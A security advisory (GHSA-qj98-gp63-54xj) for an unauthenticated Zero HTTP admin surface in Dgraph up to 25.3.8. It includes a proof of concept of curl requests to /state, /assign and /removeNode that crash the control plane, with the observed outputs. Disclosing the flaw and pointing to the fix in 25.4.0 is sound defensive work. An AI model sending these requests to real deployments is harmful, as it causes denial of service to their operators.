---
id: "ghsa-qj98-gp63-54xj"
title: "GHSA-qj98-gp63-54xj: Dgraph: Zero Unauthenticated HTTP Admin removeNode Denial of Service"
aliases:
  - "GHSA-qj98-gp63-54xj"
  - "CVE-2026-102748"
order: 79738984
ghsa:
  id: "GHSA-qj98-gp63-54xj"
  severity: "CRITICAL"
  published: "2026-10-15T20:17:22Z"
  modified: "2026-10-15T20:17:22Z"
  ecosystems:
    - "Go"
  packages:
    - "github.com/dgraph-io/dgraph/v25"
  cwes:
    - "CWE-306"
    - "CWE-862"
---

# GHSA-qj98-gp63-54xj: Dgraph: Zero Unauthenticated HTTP Admin removeNode Denial of Service

| Field | Value |
| --- | --- |
| Advisory | GHSA-qj98-gp63-54xj |
| Aliases | CVE-2026-102748 |
| GitHub severity | CRITICAL |
| CVSS_V4 | `CVSS:4.0/AV:N/AC:L/AT:N/PR:N/UI:N/VC:N/VI:H/VA:H/SC:N/SI:N/SA:H` |
| Weaknesses | [CWE-306](https://cwe.mitre.org/data/definitions/306.html), [CWE-862](https://cwe.mitre.org/data/definitions/862.html) |
| Published | 2026-10-15T20:17:22Z |
| Modified | 2026-10-15T20:17:22Z |
| Reviewed by GitHub | 2026-10-15T20:17:22Z |
| Published by NVD | 2026-10-14T19:17:05Z |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| Go | github.com/dgraph-io/dgraph/v25 | introduced 0, fixed 25.4.0 | \<= 25.3.8 |

## Details

##### Summary

Dgraph `v25.3.8` exposes a Zero HTTP administrative surface that is unauthenticated when port `6080` is reachable.

The exposed routes include:

- `/state`
- `/assign`
- `/removeNode`
- `/moveTablet`

An unauthenticated request to `/removeNode?id=1&group=0` on a single-node standalone deployment breaks the Zero control plane and leaves Alpha repeatedly failing to reconnect to `localhost:5080`.

##### Details

The issue exists because Zero administrative HTTP endpoints are registered directly without any authentication or IP-whitelist wrapper.

Relevant code paths:

- `worker/server_state.go:41`
- `dgraph/cmd/zero/run.go:295-301`
- `dgraph/cmd/zero/http.go:106-129`
- `dgraph/cmd/zero/zero.go:475-477`

The relevant behavior is:

- `disable-admin-http=false` by default
- `/removeNode` accepts attacker-controlled `id` and `group`
- `removeNode` forwards those directly into `Server.RemoveNode`
- for `group=0`, `Server.RemoveNode` immediately calls `ProposePeerRemoval`

This means a remote unauthenticated caller can directly trigger destructive membership operations if `6080` is exposed.

##### PoC

##### Read state without authentication

```bash
curl -i http://127.0.0.1:6080/state
```

Observed response included:

- Zero node `id=1`
- `groupId=0`
- `leader=true`
- cluster topology and tablet state

图片

##### Write-capable route without authentication

```bash
curl -i 'http://127.0.0.1:6080/assign?what=nsids&num=1'
```

Observed response:

```text
HTTP/1.1 200 OK
...
{"startId":"1", "endId":"1", "readOnly":"0"}
```

This confirms the admin plane is not merely informational.

图片

##### Destructive unauthenticated removeNode

```bash
curl -i 'http://127.0.0.1:6080/removeNode?id=1&group=0'
```

Observed result:

```text
curl: (52) Empty reply from server
```

图片

Immediately afterward:

```bash
curl -i http://127.0.0.1:6080/health
```

Observed result:

```text
curl: (56) Recv failure: Connection reset by peer
```

图片

Alpha health was still locally reachable, but Alpha logs began repeatedly reporting:

```text
dial tcp [::1]:5080: connect: connection refused
```

图片

This confirms the request reached the destructive path and disrupted the Zero control plane.

##### Impact

Any deployment that exposes Zero HTTP on `6080` exposes destructive unauthenticated administrative capabilities.

An attacker can:

- read cluster topology and control-plane metadata
- allocate IDs and timestamps
- invoke destructive membership actions
- disrupt the Zero control plane
- indirectly destabilize Alpha nodes that depend on Zero connectivity

This is a high-value unauthenticated administrative exposure and, in the reproduced case, a practical denial of service against the control plane.

## References

- WEB: <https://github.com/dgraph-io/dgraph/security/advisories/GHSA-qj98-gp63-54xj>
- ADVISORY: <https://nvd.nist.gov/vuln/detail/CVE-2026-102748>
- WEB: <https://github.com/dgraph-io/dgraph/commit/c32f6041387fa631dbc057e265b71aec3384ead1>
- PACKAGE: <https://github.com/dgraph-io/dgraph>
- WEB: <https://github.com/dgraph-io/dgraph/releases/tag/v25.4.0>
